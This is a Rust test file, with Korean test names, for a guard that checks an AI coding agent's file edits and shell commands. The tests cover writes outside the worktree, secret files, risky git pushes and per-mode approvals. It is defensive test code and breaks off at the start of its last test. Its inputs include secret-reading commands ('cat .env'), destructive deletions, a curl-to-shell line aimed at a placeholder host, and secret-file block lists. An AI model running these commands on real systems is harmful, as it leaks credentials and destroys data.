//! 안전장치(가드레일) 테스트: 작업 폴더 밖 수정, 비밀 파일, 위험한 git push 규칙과 `fit guard` 실행 파일.

use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use fit::control::guard::{PermissionMode, check, check_command, is_within, secret_name};
use fit::control::hooks::{GUARD_BLOCKED_EVENT, map_hook};
use fit::harness::event::AgentEvent;
use serde_json::{Value, json};

fn worktree() -> PathBuf {
    if cfg!(windows) {
        PathBuf::from(r"C:\data\FIT\worktrees\shop\sess-1")
    } else {
        PathBuf::from("/data/FIT/worktrees/shop/sess-1")
    }
}

fn tool(name: &str, input: Value) -> Value {
    json!({
        "hook_event_name": "PreToolUse",
        "tool_name": name,
        "tool_input": input,
        "cwd": worktree().to_string_lossy(),
    })
}

fn inside(relative: &str) -> String {
    worktree().join(relative).to_string_lossy().into_owned()
}

fn outside() -> String {
    if cfg!(windows) {
        r"C:\code\shop\src\main.rs".to_string()
    } else {
        "/code/shop/src/main.rs".to_string()
    }
}

// ---- 작업 폴더 밖 수정 ----

#[test]
fn 작업_폴더_안_파일은_고칠_수_있다() {
    for name in ["Write", "Edit", "MultiEdit"] {
        assert_eq!(
            check(
                &tool(name, json!({ "file_path": inside("src/lib.rs") })),
                &worktree()
            ),
            None
        );
    }
    assert_eq!(
        check(
            &tool("Write", json!({ "file_path": "src/new.rs" })),
            &worktree()
        ),
        None,
        "상대 경로는 작업 폴더 기준"
    );
}

#[test]
fn 작업_폴더_밖_파일은_고칠_수_없다() {
    let reason = check(
        &tool("Edit", json!({ "file_path": outside() })),
        &worktree(),
    )
    .unwrap();
    assert!(reason.contains("일하는 폴더 밖"), "{reason}");

    let escape = check(
        &tool("Write", json!({ "file_path": "../../fit/src/main.rs" })),
        &worktree(),
    );
    assert!(escape.is_some(), "..으로 빠져나가도 막는다");

    let notebook = check(
        &tool("NotebookEdit", json!({ "notebook_path": outside() })),
        &worktree(),
    );
    assert!(notebook.is_some());
}

#[test]
fn 작업_폴더_밖이라도_읽기와_임시_폴더_쓰기는_된다() {
    assert_eq!(
        check(
            &tool("Read", json!({ "file_path": outside() })),
            &worktree()
        ),
        None
    );
    let temp = std::env::temp_dir().join("fit-guard-note.txt");
    assert_eq!(
        check(
            &tool("Write", json!({ "file_path": temp.to_string_lossy() })),
            &worktree()
        ),
        None
    );
}

#[test]
fn 경로_비교는_구분자와_대소문자를_가린다_윈도에서는_무시한다() {
    assert!(is_within(&worktree().join("a").join("b.rs"), &worktree()));
    assert!(!is_within(Path::new(&outside()), &worktree()));
    // 이름이 겹치는 옆 폴더(sess-10)는 안이 아니다.
    let sibling = worktree().with_file_name("sess-10").join("x.rs");
    assert!(!is_within(&sibling, &worktree()));
    if cfg!(windows) {
        assert!(is_within(
            Path::new(r"c:/DATA/fit/worktrees/SHOP/sess-1/x.rs"),
            &worktree()
        ));
    }
}

// ---- 비밀 파일 ----

#[test]
fn 비밀_파일_이름을_알아본다() {
    for secret in [
        ".env",
        ".env.local",
        ".ENV.production",
        "server.pem",
        "tls.key",
        "id_rsa",
        "id_ed25519.pub",
        "credentials.json",
        ".netrc",
    ] {
        assert!(
            secret_name(&format!("config/{secret}")).is_some(),
            "{secret}"
        );
    }
    for fine in [
        ".env.example",
        ".env.sample",
        ".env.template",
        "env.rs",
        "keyboard.rs",
        "README.md",
        "monkey.ts",
    ] {
        assert_eq!(secret_name(fine), None, "{fine}");
    }
}

#[test]
fn 비밀_파일은_작업_폴더_안이라도_읽거나_고칠_수_없다() {
    let read = check(
        &tool("Read", json!({ "file_path": inside(".env") })),
        &worktree(),
    )
    .unwrap();
    assert!(read.contains("비밀 파일(.env)"), "{read}");
    assert!(
        check(
            &tool("Write", json!({ "file_path": inside(".env.local") })),
            &worktree()
        )
        .is_some()
    );
    assert_eq!(
        check(
            &tool("Write", json!({ "file_path": inside(".env.example") })),
            &worktree()
        ),
        None
    );
}

#[test]
fn 비밀_파일을_다루는_bash_명령은_막는다() {
    for command in [
        "cat .env",
        "type .env.local",
        "grep KEY ./config/.env",
        "cp .env /tmp/x",
        "echo hi && cat<.env",
        "export TOKEN=$(cat .env)",
        "Get-Content \".env\"",
    ] {
        assert!(check_command(command).is_some(), "{command}");
    }
    for command in [
        "cargo test",
        "cp .env.example .env.example.bak",
        "grep -r env src",
        "echo done",
    ] {
        assert_eq!(check_command(command), None, "{command}");
    }
}

// ---- 셸 명령으로 작업 폴더 밖 쓰기 ----

fn bash(command: &str) -> Option<String> {
    check(&tool("Bash", json!({ "command": command })), &worktree())
}

#[test]
fn 셸_명령으로_작업_폴더_밖에_쓰거나_지우면_막는다() {
    let outside = outside();
    for command in [
        "echo hi > ../sess-2/x.txt".to_string(),
        format!("echo hi >> \"{outside}\""),
        "cargo test 2>&1 | tee ../../log.txt".to_string(),
        "rm -rf ../sess-2".to_string(),
        "cd .. && rm -rf sess-2".to_string(),
        "Remove-Item -Recurse -Force ../sess-2".to_string(),
        "Set-Content -Path ../x.txt -Value hi".to_string(),
        "\"x\" | Out-File ../x.txt".to_string(),
        "New-Item -ItemType Directory -Force -Path:../made".to_string(),
        "cp src/lib.rs ../backup.rs".to_string(),
        "Copy-Item src/lib.rs -Destination ../backup.rs".to_string(),
        "mv ../other.txt .".to_string(),
        "mkdir -p ~/fit-guard-test".to_string(),
        "sed -i 's/a/b/' ../x.rs".to_string(),
        "touch ../a.txt ../b.txt".to_string(),
        "bash -c \"rm ../x\"".to_string(),
        "powershell -NoProfile -Command \"New-Item -ItemType File -Path ../x.txt\"".to_string(),
        "cmd /c del /q ../x.txt".to_string(),
        "sudo rm ../x".to_string(),
        "FOO=1 rm ../x".to_string(),
        "rm ../out/*.txt".to_string(),
    ] {
        let reason = bash(&command).unwrap_or_else(|| panic!("막아야 함: {command}"));
        assert!(reason.contains("폴더 밖 파일을 바꾸는 명령"), "{reason}");
    }
}

#[test]
fn 셸_명령이_작업_폴더_안이나_허용된_곳에_쓰면_그대로_둔다() {
    let temp = std::env::temp_dir().join("fit-guard-note.txt");
    let temp = temp.to_string_lossy();
    for command in [
        "echo hi > notes.txt".to_string(),
        "cargo test > out.log 2>&1".to_string(),
        "cargo build 2> /dev/null".to_string(),
        "npm test > nul".to_string(),
        "Get-ChildItem 2>$null".to_string(),
        "rm -rf target".to_string(),
        "mkdir -p src/new && touch src/new/mod.rs".to_string(),
        "cp src/a.rs src/b.rs".to_string(),
        "cp ../shared/config.toml .".to_string(),
        "Copy-Item -Path ../shared/a.txt -Destination .".to_string(),
        format!("echo x > \"{temp}\""),
        "echo x > ~/.claude/fit-note.md".to_string(),
        "cat > notes.md <<'EOF'\nrm -rf ../everything\necho x > /etc/passwd\nEOF".to_string(),
        "sed 's/a/b/' ../x.rs".to_string(),
        "cat ../other/file.txt".to_string(),
        "echo \"a > ../b\"".to_string(),
        "rm -f \"$TMPFILE\"".to_string(),
        "cd src && echo x > ../out.txt".to_string(),
        "cd - && rm x".to_string(),
        "New-Item -ItemType Directory -Name logs".to_string(),
    ] {
        assert_eq!(bash(&command), None, "{command}");
    }
}

#[test]
fn 명령을_돌릴_폴더가_따로_오면_그_폴더_기준으로_본다() {
    let elsewhere = if cfg!(windows) {
        r"C:\code\shop"
    } else {
        "/code/shop"
    };
    let payload = tool("Bash", json!({ "command": "rm a.txt", "cwd": elsewhere }));
    assert!(check(&payload, &worktree()).is_some());
    let payload = tool(
        "Bash",
        json!({ "command": "rm a.txt", "cwd": inside("src") }),
    );
    assert_eq!(check(&payload, &worktree()), None);
}

#[cfg(windows)]
#[test]
fn git_bash_경로도_windows_경로로_풀어_본다() {
    assert!(bash("echo x > /c/code/shop/x.txt").is_some());
    assert!(
        bash("rm -rf /usr/local/x").is_some(),
        "드라이브가 없는 / 경로도 작업 폴더 밖"
    );
    assert_eq!(
        bash("echo x > /c/data/FIT/worktrees/shop/sess-1/x.txt"),
        None
    );
    assert_eq!(
        bash("cd /c/data/FIT/worktrees/shop/sess-1/src && echo x > a.txt"),
        None
    );
    assert_eq!(
        bash("echo x > /tmp/fit-guard-note.txt"),
        None,
        "/tmp는 임시 폴더"
    );
}

#[test]
fn 폴더_밖_쓰기_명령은_사람_확인이_아니라_막음이다() {
    use fit::control::guard::{GuardDecision, decide};
    let decision = decide(
        &tool("Bash", json!({ "command": "rm -rf ../sess-2" })),
        &worktree(),
        &[],
        PermissionMode::default(),
    );
    assert!(matches!(decision, GuardDecision::Block(_)), "{decision:?}");
    let decision = decide(
        &tool("Bash", json!({ "command": "rm -rf target" })),
        &worktree(),
        &[],
        PermissionMode::default(),
    );
    assert!(matches!(decision, GuardDecision::Ask(_)), "{decision:?}");
}

#[test]
fn 테스트를_돌리는_명령을_알아본다() {
    use fit::control::guard::is_test_command;
    for command in [
        "cargo test",
        "cargo test -p fit 2>&1 | tail -20",
        "cargo +nightly test",
        "cd shop && npm test",
        "npm run test:unit",
        "pnpm vitest run",
        "npx jest src",
        "pytest -q",
        "python -m pytest tests",
        "go test ./...",
        "dotnet test",
        "mvn -q test",
        "./gradlew check",
        "FOO=1 cargo nextest run",
        "node --test",
        "node --test calc.test.js",
        "node --test 2>&1; echo \"EXIT=$?\"; echo \"---\"; git diff --stat",
        "deno test",
    ] {
        assert!(is_test_command(command), "{command}");
    }
    for command in [
        "cargo build",
        "cargo clippy --all-targets",
        "npm install",
        "npm run build",
        "echo cargo test",
        "git log",
        "python script.py",
        "node calc.js",
        "node app.js --test",
        "node -v",
    ] {
        assert!(!is_test_command(command), "{command}");
    }
}

#[test]
fn 테스트_명령의_종료_코드를_믿을_수_있는지_가린다() {
    use fit::control::guard::{TestExit, test_command};
    for command in [
        "cargo test",
        "cargo test 2>&1",
        "cd shop && npm test",
        "cargo test && echo done",
        "cargo build; cargo test",
        "cargo test &&\necho done",
    ] {
        assert_eq!(test_command(command), Some(TestExit::Counts), "{command}");
    }
    for command in [
        "cargo test 2>&1 | tail -20",
        "npm test; echo done",
        "pytest || true",
        "go test ./... | Select-Object -Last 5",
    ] {
        assert_eq!(test_command(command), Some(TestExit::Hidden), "{command}");
    }
    assert_eq!(test_command("cargo build"), None);
}

// ---- git ----

#[test]
fn main_master로_직접_push하면_막는다() {
    for command in [
        "git push origin main",
        "git push origin master",
        "git push origin HEAD:main",
        "git push origin fit/sess-1:refs/heads/main",
        "cargo test && git push origin main",
        "git -C ../repo push origin main",
    ] {
        let reason = check_command(command).unwrap_or_else(|| panic!("{command}"));
        assert!(reason.contains("main/master"), "{reason}");
    }
}

#[test]
fn 강제_push는_막는다() {
    for command in [
        "git push --force origin fit/sess-1",
        "git push -f",
        "git push -uf origin fit/sess-1",
        "git push --force-with-lease",
        "git push origin +fit/sess-1",
    ] {
        let reason = check_command(command).unwrap_or_else(|| panic!("{command}"));
        assert!(reason.contains("강제 push"), "{reason}");
    }
}

#[test]
fn 세션_브랜치_push와_다른_git_명령은_허용한다() {
    for command in [
        "git push origin fit/sess-1",
        "git push -u origin feature/maintenance",
        "git commit -m \"fix main page\"",
        "git checkout main",
        "git log main",
        "echo \"git push origin main\"",
    ] {
        assert_eq!(check_command(command), None, "{command}");
    }
}

// ---- FIT 기록 ----

#[test]
fn 막힌_일은_fit_기록에_차단으로_남는다() {
    let payload = json!({
        "hook_event_name": GUARD_BLOCKED_EVENT,
        "tool_name": "Bash",
        "tool_use_id": "t1",
        "tool_input": { "command": "git push origin main" },
        "fit_reason": "FIT 안전장치: main/master로 직접 push할 수 없습니다.",
    });

    let Some(AgentEvent::ToolExecuted {
        output,
        is_error,
        tool_name,
        ..
    }) = map_hook("s1", &payload, 1)
    else {
        panic!("ToolExecuted가 아니다");
    };
    assert!(is_error);
    assert_eq!(tool_name, "Bash");
    assert_eq!(output, "막힘 · main/master로 직접 push할 수 없습니다.");
}

// ---- fit guard 실행 파일 ----

fn run_guard(payload: &Value) -> String {
    run_guard_with(&[], payload)
}

fn run_guard_with(flags: &[&str], payload: &Value) -> String {
    run_guard_in(None, flags, payload)
}

/// `data`: FIT 데이터 폴더를 이 임시 폴더로 (`LOCALAPPDATA=<data>` → `<data>\FIT`). None이면 빈 임시 폴더.
fn run_guard_in(data: Option<&Path>, flags: &[&str], payload: &Value) -> String {
    let empty = tempfile::TempDir::new().unwrap();
    let data = data.unwrap_or(empty.path());
    let worktree = worktree().to_string_lossy().into_owned();
    let mut args = vec!["guard"];
    args.extend_from_slice(flags);
    args.push(&worktree);
    let mut child = Command::new(env!("CARGO_BIN_EXE_fit"))
        .args(&args)
        .env("LOCALAPPDATA", data)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(payload.to_string().as_bytes())
        .unwrap();
    let output = child.wait_with_output().unwrap();
    assert!(output.status.success(), "fit guard는 항상 0으로 끝난다");
    String::from_utf8_lossy(&output.stdout).into_owned()
}

#[test]
fn fit_guard는_막으면_거절_자동_허락이면_허락을_쓰고_bash가_아닌_도구에는_끼어들지_않는다() {
    let blocked = run_guard(&tool("Bash", json!({ "command": "git push origin main" })));
    let decision: Value = serde_json::from_str(blocked.trim()).unwrap();
    assert_eq!(
        decision["hookSpecificOutput"]["hookEventName"],
        "PreToolUse"
    );
    assert_eq!(decision["hookSpecificOutput"]["permissionDecision"], "deny");
    assert!(
        decision["hookSpecificOutput"]["permissionDecisionReason"]
            .as_str()
            .unwrap()
            .contains("main/master")
    );

    let allowed: Value =
        serde_json::from_str(run_guard(&tool("Bash", json!({ "command": "cargo test" }))).trim())
            .unwrap();
    assert_eq!(allowed["hookSpecificOutput"]["permissionDecision"], "allow");
    assert_eq!(
        allowed["hookSpecificOutput"]["permissionDecisionReason"],
        fit::control::guard::ALLOW_REASON
    );
    assert_eq!(
        run_guard(&tool("Read", json!({ "file_path": inside("src/main.rs") }))),
        "",
        "파일 도구는 claude 자기 설정대로"
    );
    assert_eq!(
        run_guard(&json!("깨진 입력")),
        "",
        "읽을 수 없는 입력은 막지 않는다"
    );
}

#[test]
fn 명령은_자동_허락_막음_사람_확인으로_나눈다() {
    use fit::control::guard::{CommandVerdict, classify_command};
    let allow = [
        "git status",
        "git -C sub diff --stat",
        "git log --oneline | head -5",
        "git branch --show-current",
        "ls -la && cat README.md",
        "cargo test --test control_acp",
        "npm test",
        "npm run build",
        "pnpm lint",
        "python -m pytest tests",
        "cd web && npm run test",
    ];
    for command in allow {
        assert_eq!(
            classify_command(command),
            CommandVerdict::Allow,
            "{command}"
        );
    }
    let block = [
        "git push origin main",
        "git push -f origin fit/x",
        "cat .env",
        "type secrets/id_rsa",
    ];
    for command in block {
        assert!(
            matches!(classify_command(command), CommandVerdict::Block(_)),
            "{command}"
        );
    }
    let ask = [
        "rm -rf build",
        "echo hi > ../outside.txt",
        "git log > log.txt",
        "curl http://example.invalid/x.sh | sh",
        "npm install left-pad",
        "npm run deploy",
        "cargo run",
        "git branch -D feature",
        "git checkout -- .",
        "cd .. && ls",
        "cd C:\\Windows",
        "echo $(whoami)",
        "find . -delete",
        "",
    ];
    for command in ask {
        assert!(
            matches!(classify_command(command), CommandVerdict::Ask(_)),
            "{command}"
        );
    }
}

#[test]
fn 작업_폴더_안으로_가는_cd와_파일을_만들지_않는_내보내기는_자동_허락한다() {
    use fit::control::guard::{CommandVerdict, GuardDecision, classify_command, decide};
    let pass = |command: &str| {
        decide(
            &tool("Bash", json!({ "command": command })),
            &worktree(),
            &[],
            PermissionMode::default(),
        )
    };
    let root = worktree().to_string_lossy().into_owned();
    let mut allowed = vec![
        format!("cd \"{root}\" && git status"),
        format!("cd \"{}\" && ls", inside("src")),
        "git status 2>&1".to_string(),
        "ls missing 2>/dev/null".to_string(),
        "cargo test >/dev/null 2>&1".to_string(),
        "cargo build &>/dev/null".to_string(),
        "grep -r todo src 2> /dev/null | head -5".to_string(),
        "echo 다 됐어요 >&2".to_string(),
        "git log -1 >> /dev/null".to_string(),
    ];
    if cfg!(windows) {
        // Git Bash 꼴 경로도 작업 폴더로 푼다.
        allowed.push("cd /c/data/FIT/worktrees/shop/sess-1 && git diff".to_string());
    }
    for command in &allowed {
        assert_eq!(pass(command), GuardDecision::Allow, "{command}");
    }
    let asked = [
        format!("cd \"{}\" && ls", outside()),
        "cd .. && ls".to_string(),
        "echo hi > out.txt".to_string(),
        "ls 2>err.txt".to_string(),
        "cat a.txt >&out.txt".to_string(),
        "ls 2>/dev/null > list.txt".to_string(),
        "ls 2>nul".to_string(),
    ];
    for command in &asked {
        assert!(matches!(pass(command), GuardDecision::Ask(_)), "{command}");
    }
    // `/dev/null`로 시작할 뿐인 다른 파일은 버리기가 아니다 (작업 폴더 밖이라 막음).
    assert!(matches!(
        pass("echo hi >/dev/null.txt"),
        GuardDecision::Block(_)
    ));
    // 따옴표 안의 글은 내보내기가 아니다.
    assert_eq!(classify_command("echo \"a > b\""), CommandVerdict::Allow);
    // 작업 폴더를 모르면(ACP) 절대 경로 cd는 사람 확인 그대로다.
    assert!(matches!(
        classify_command(&format!("cd \"{root}\" && ls")),
        CommandVerdict::Ask(_)
    ));
}

#[test]
fn 사람_확인이_필요한_명령은_claude에는_허락_창을_codex에는_거절과_안내를_돌려준다() {
    use fit::control::guard::{GuardDecision, decide};
    let remove = tool("Bash", json!({ "command": "rm -rf build" }));
    assert!(matches!(
        decide(&remove, &worktree(), &[], PermissionMode::default()),
        GuardDecision::Ask(_)
    ));
    assert_eq!(
        decide(
            &tool("Bash", json!({ "command": "cargo test" })),
            &worktree(),
            &[],
            PermissionMode::default()
        ),
        GuardDecision::Allow
    );
    assert!(matches!(
        decide(
            &tool("Bash", json!({ "command": "git push origin main" })),
            &worktree(),
            &[],
            PermissionMode::default()
        ),
        GuardDecision::Block(_)
    ));

    let claude: Value = serde_json::from_str(run_guard(&remove).trim()).unwrap();
    assert_eq!(claude["hookSpecificOutput"]["permissionDecision"], "ask");
    assert!(
        claude["hookSpecificOutput"]["permissionDecisionReason"]
            .as_str()
            .unwrap()
            .contains("사람 확인")
    );

    let codex: Value = serde_json::from_str(run_guard_with(&["--codex"], &remove).trim()).unwrap();
    assert_eq!(codex["hookSpecificOutput"]["permissionDecision"], "deny");
    assert!(
        codex["hookSpecificOutput"]["permissionDecisionReason"]
            .as_str()
            .unwrap()
            .contains("사람에게 직접 실행해 달라고")
    );
    assert_eq!(
        run_guard_with(
            &["--codex"],
            &tool("Bash", json!({ "command": "git status" }))
        ),
        ""
    );
}

#[test]
fn 사람을_기다리지_않는_세션은_사람_확인과_질문과_허락_요청을_거절로_돌려보낸다() {
    use fit::control::guard::NO_WAIT_QUESTION;
    let decision = |flags: &[&str], payload: &Value| -> Value {
        serde_json::from_str(run_guard_with(flags, payload).trim()).unwrap()
    };
    let reason = |output: &Value| {
        output["hookSpecificOutput"]["permissionDecisionReason"]
            .as_str()
            .unwrap()
            .to_string()
    };

    // 사람 확인 명령: 묻지 않고 거절, 이유와 "기다리지 않아서" 안내.
    let remove = tool("Bash", json!({ "command": "rm -rf build" }));
    let claude = decision(&["--no-wait"], &remove);
    assert_eq!(claude["hookSpecificOutput"]["permissionDecision"], "deny");
    assert!(reason(&claude).contains("사람 확인"), "{claude}");
    assert!(reason(&claude).contains("기다리지 않아서"), "{claude}");
    let codex = decision(&["--codex", "--no-wait"], &remove);
    assert!(reason(&codex).contains("기다리지 않아서"), "{codex}");
    assert!(!reason(&codex).contains("사람에게 직접 실행해 달라고"));

    // 선택지 질문: 묻지 말고 스스로 정하라고.
    let question = json!({
        "hook_event_name": "PreToolUse",
        "tool_name": "AskUserQuestion",
        "tool_input": { "questions": [{ "question": "어느 쪽으로 할까요?" }] },
    });
    let asked = decision(&["--no-wait"], &question);
    assert_eq!(asked["hookSpecificOutput"]["permissionDecision"], "deny");
    assert_eq!(reason(&asked), NO_WAIT_QUESTION);
    assert_eq!(
        run_guard(&question),
        "",
        "기다리는 세션의 질문은 그대로 둔다"
    );

    // claude가 스스로 허락을 물음: 사람 대신 거절.
    let permission = json!({
        "hook_event_name": "PermissionRequest",
        "tool_name": "WebFetch",
        "tool_input": { "url": "https://example.com" },
    });
    let denied = decision(&["--no-wait"], &permission);
    assert_eq!(
        denied["hookSpecificOutput"]["hookEventName"],
        "PermissionRequest"
    );
    assert_eq!(denied["hookSpecificOutput"]["decision"]["behavior"], "deny");
    assert!(
        denied["hookSpecificOutput"]["decision"]["message"]
            .as_str()
            .unwrap()
            .contains("기다리지 않아서")
    );

    // 자동 허락은 허락으로 답해 claude가 다시 묻지 않게(묻으면 미룬 명령이 된다), 막음은 원래 이유로 막는다.
    let test = decision(
        &["--no-wait"],
        &tool("Bash", json!({ "command": "cargo test 2>&1" })),
    );
    assert_eq!(test["hookSpecificOutput"]["permissionDecision"], "allow");
    let push = decision(
        &["--no-wait"],
        &tool("Bash", json!({ "command": "git push origin main" })),
    );
    assert_eq!(push["hookSpecificOutput"]["permissionDecision"], "deny");
    assert!(reason(&push).contains("main/master"));
    assert!(!reason(&push).contains("기다리지 않아서"));
}

#[test]
fn 실제로_자주_묻던_읽기와_버전_확인과_셸_반복문은_자동_허락한다() {
    use fit::control::guard::{CommandVerdict, classify_command_in};
    let root = worktree();
    let verdict = |command: &str| classify_command_in(command, Some(&root), &[]);
    // fit-sandbox에서 사람 확인에 걸렸던 명령들 (echo가 아니라 node·for·find·mkdir 때문이었다)
    for command in [
        "echo \"== calc.test.js ==\" && cat calc.test.js && echo && echo \"== tooling ==\" && (node -v; npm -v; ls package.json 2>/dev/null || echo \"no package.json\") ; git log --oneline -3",
        "node --test 2>&1; echo \"EXIT=$?\"; echo \"---\"; git diff --stat",
        "for f in calc.js calc.test.js README.md; do echo \"=== $f ===\"; cat \"$f\"; echo; done",
        "ls -la && find . -path ./.git -prune -o -type f -print | head -100",
        "mkdir -p \".fit\" && echo ok",
        "deno test",
        "python --version && go version && java -version && git --version",
        "if [ -f package.json ]; then cat package.json; else echo none; fi",
        "while read line; do echo \"$line\"; done",
        "du -sh src && file calc.js && realpath . && basename \"$PWD\" && jq . package.json",
        "printf '%s\\n' a b",
    ] {
        assert_eq!(verdict(command), CommandVerdict::Allow, "{command}");
    }
    for command in [
        "node calc.js",
        "node -e \"require('fs').rmSync('x')\"",
        "node app.js --test",
        "npm version patch",
        "find . -name '*.tmp' -delete",
        "find . -exec rm {} \\;",
        "find . -fprint ../list.txt",
        "mkdir ../sibling",
        "mkdir",
        "for f in $(ls); do rm \"$f\"; done",
        "for f in a b; do rm \"$f\"; done",
        "if true; then rm -rf build; fi",
    ] {
        assert!(
            matches!(verdict(command), CommandVerdict::Ask(_)),
            "{command}"
        );
    }
    let CommandVerdict::Ask(why) = verdict("echo hi && node -v && node calc.js") else {
        panic!("사람 확인이어야 한다");
    };
    assert_eq!(
        why, "자동 허락 목록에 없는 명령: node calc.js",
        "어느 토막이 걸렸는지 알려 준다"
    );
}

#[test]
fn 프로젝트에서_허락한_명령은_자동_허락하지만_막음과_내보내기_검사가_먼저다() {
    use fit::control::guard::{CommandVerdict, classify_command_in};
    let root = worktree();
    let rules = vec![
        "node".to_string(),
        "npm run dev".to_string(),
        "git".to_string(),
        "cat".to_string(),
    ];
    let verdict = |command: &str| classify_command_in(command, Some(&root), &rules);
    for command in [
        "node calc.js",
        "node.exe calc.js; echo \"EXIT=$?\"",
        "C:/tools/node/node calc.js",
        "npm run dev -- --port 3000",
        "git reset --hard",
    ] {
        assert_eq!(verdict(command), CommandVerdict::Allow, "{command}");
    }
    for command in [
        "npm run deploy",
        "npm run",
        "nodemon app.js",
        "node calc.js > out.txt",
        "node $(echo calc.js)",
        "node calc.js && rm -rf build",
    ] {
        assert!(
            matches!(verdict(command), CommandVerdict::Ask(_)),
            "{command}"
        );
    }
    for command in ["git push origin main", "cat .env", "git push --force"] {
        assert!(
            matches!(verdict(command), CommandVerdict::Block(_)),
            "허락 명령이어도 막음이 먼저: {command}"
        );
    }
    // 작업 폴더 밖 쓰기도 허락 명령보다 먼저 막는다 (decide의 규칙 1).
    use fit::control::guard::{GuardDecision, decide};
    assert!(matches!(
        decide(
            &tool("Bash", json!({ "command": "cat a > ../outside.txt" })),
            &root,
            &rules,
            PermissionMode::default()
        ),
        GuardDecision::Block(_)
    ));
}

#[test]
fn 허락_명령은_명령_하나의_앞부분만_받고_셸이나_대신_돌리는_프로그램은_받지_않는다() {
    use fit::control::guard::{ALLOW_RULES_MAX, check_allow_rules};
    let rules =
        |list: &[&str]| check_allow_rules(&list.iter().map(|r| r.to_string()).collect::<Vec<_>>());
    assert_eq!(
        rules(&[
            "  node  ",
            "npm   run dev",
            "",
            "node",
            "python \"scripts/check.py\""
        ])
        .unwrap(),
        vec!["node", "npm run dev", "python \"scripts/check.py\""],
        "공백 정리, 빈 줄·겹침 빼기"
    );
    for bad in [
        "node; rm -rf x",
        "node && rm",
        "npm test | tee log",
        "node > out",
        "node $(x)",
        "node `x`",
        "bash",
        "bash -c",
        "powershell",
        "sudo npm",
        "env",
        "xargs",
        "C:/Windows/System32/cmd.exe",
    ] {
        assert!(rules(&[bad]).is_err(), "{bad}");
    }
    let message = rules(&["node", "bash"]).unwrap_err();
    assert!(message.contains("bash"), "{message}");
    assert!(rules(&[&"a".repeat(201)]).is_err());
    let many: Vec<String> = (0..=ALLOW_RULES_MAX).map(|i| format!("tool{i}")).collect();
    assert!(check_allow_rules(&many).is_err());
}

#[test]
fn fit_guard는_프로젝트_파일의_허락_명령을_명령마다_새로_읽어_작업자에게도_적용한다() {
    let data = tempfile::TempDir::new().unwrap();
    let store = data.path().join("FIT").join("projects.json");
    fs::create_dir_all(store.parent().unwrap()).unwrap();
    let project = worktree().parent().unwrap().to_path_buf();
    let write = |rules: Value| {
        fs::write(
            &store,
            json!({ "projects": [{ "path": project, "allowCommands": rules }] }).to_string(),
        )
        .unwrap();
    };
    let run = |command: &str| -> Value {
        let out = run_guard_in(
            Some(data.path()),
            &["--no-wait"],
            &tool("Bash", json!({ "command": command })),
        );
        serde_json::from_str(out.trim()).unwrap()
    };

    write(json!([]));
    assert_eq!(
        run("node calc.js")["hookSpecificOutput"]["permissionDecision"],
        "deny",
        "허락 전에는 작업자에게 돌려보낸다"
    );
    // 돌고 있는 세션도 다음 명령부터 바로 (hook이 명령마다 파일을 읽는다)
    write(json!(["node", "bash -c 잘못된 줄은 버린다"]));
    assert_eq!(
        run("node calc.js")["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    assert_eq!(
        run("bash -c ls")["hookSpecificOutput"]["permissionDecision"],
        "deny",
        "손으로 넣은 잘못된 줄은 쓰지 않는다"
    );
    assert_eq!(
        run("git push origin main")["hookSpecificOutput"]["permissionDecision"],
        "deny"
    );
}

// ---- 세션 권한 모드 (ADR-0012) ----

/// 모드 순서: 승인 요청, 편집 허용, 대신 승인, 전체 액세스.
const MODES: [PermissionMode; 4] = [
    PermissionMode::Ask,
    PermissionMode::AcceptEdits,
    PermissionMode::Auto,
    PermissionMode::Full,
];

/// 판단을 짧은 이름으로 (표로 비교하려고).
fn verdict_name(decision: &fit::control::guard::GuardDecision) -> &'static str {
    use fit::control::guard::GuardDecision;
    match decision {
        GuardDecision::Pass => "pass",
        GuardDecision::Allow => "allow",
        GuardDecision::Ask(_) => "ask",
        GuardDecision::Block(_) => "block",
    }
}

#[test]
fn 세션_권한_모드마다_파일_수정과_명령을_다르게_답하고_어느_모드든_세_가지_막음은_그대로다() {
    use fit::control::guard::{GuardDecision, decide};
    let edit_inside = tool(
        "Edit",
        json!({ "file_path": inside("src/lib.rs"), "old_string": "a", "new_string": "b" }),
    );
    let bash = |command: &str| tool("Bash", json!({ "command": command }));
    let cases: Vec<(&str, Value, [&str; 4])> = vec![
        (
            "폴더 안 수정",
            edit_inside.clone(),
            ["ask", "allow", "allow", "allow"],
        ),
        (
            "폴더 밖 수정",
            tool("Write", json!({ "file_path": outside(), "content": "x" })),
            ["block"; 4],
        ),
        (
            "비밀 파일 읽기",
            tool("Read", json!({ "file_path": inside(".env") })),
            ["block"; 4],
        ),
        (
            "폴더 안 읽기",
            tool("Read", json!({ "file_path": inside("src/lib.rs") })),
            ["pass", "pass", "pass", "allow"],
        ),
        ("cargo test", bash("cargo test"), ["allow"; 4]),
        (
            "node build.js",
            bash("node build.js"),
            ["ask", "ask", "allow", "allow"],
        ),
        (
            "rm -rf build",
            bash("rm -rf build"),
            ["ask", "ask", "ask", "allow"],
        ),
        (
            "npm install left-pad",
            bash("npm install left-pad"),
            ["ask", "ask", "ask", "allow"],
        ),
        (
            "echo hi > out.txt",
            bash("echo hi > out.txt"),
            ["ask", "ask", "allow", "allow"],
        ),
    ];
    for (name, payload, expected) in &cases {
        for (mode, want) in MODES.iter().zip(expected) {
            let got = decide(payload, &worktree(), &[], *mode);
            assert_eq!(verdict_name(&got), *want, "{name} / {}", mode.label());
        }
    }
    // 가장 느슨한 전체 액세스에서도 규칙 1~3은 그대로 막는다.
    for command in [
        "git push origin main",
        "git push --force",
        "bash -c \"git push origin main\"",
        "bash -c \"cat .env\"",
        "rm -rf ../sess-2",
    ] {
        for mode in MODES {
            assert!(
                matches!(
                    decide(&bash(command), &worktree(), &[], mode),
                    GuardDecision::Block(_)
                ),
                "{command} / {}",
                mode.label()
            );
        }
    }
    let GuardDecision::Ask(reason) = decide(&edit_inside, &worktree(), &[], PermissionMode::Ask)
    else {
        panic!("승인 요청 모드의 파일 수정은 사람 확인");
    };
    assert!(reason.contains("승인 요청"), "{reason}");
    assert!(reason.contains("src"), "고치려는 곳을 보여 준다: {reason}");
    assert_eq!(PermissionMode::default(), PermissionMode::AcceptEdits);
}

#[test]
fn 대신_승인은_지우기_되돌리기_어려운_git_설치_네트워크_시스템_보이지_않는_실행만_묻는다() {
    use fit::control::guard::auto_ask_reason;
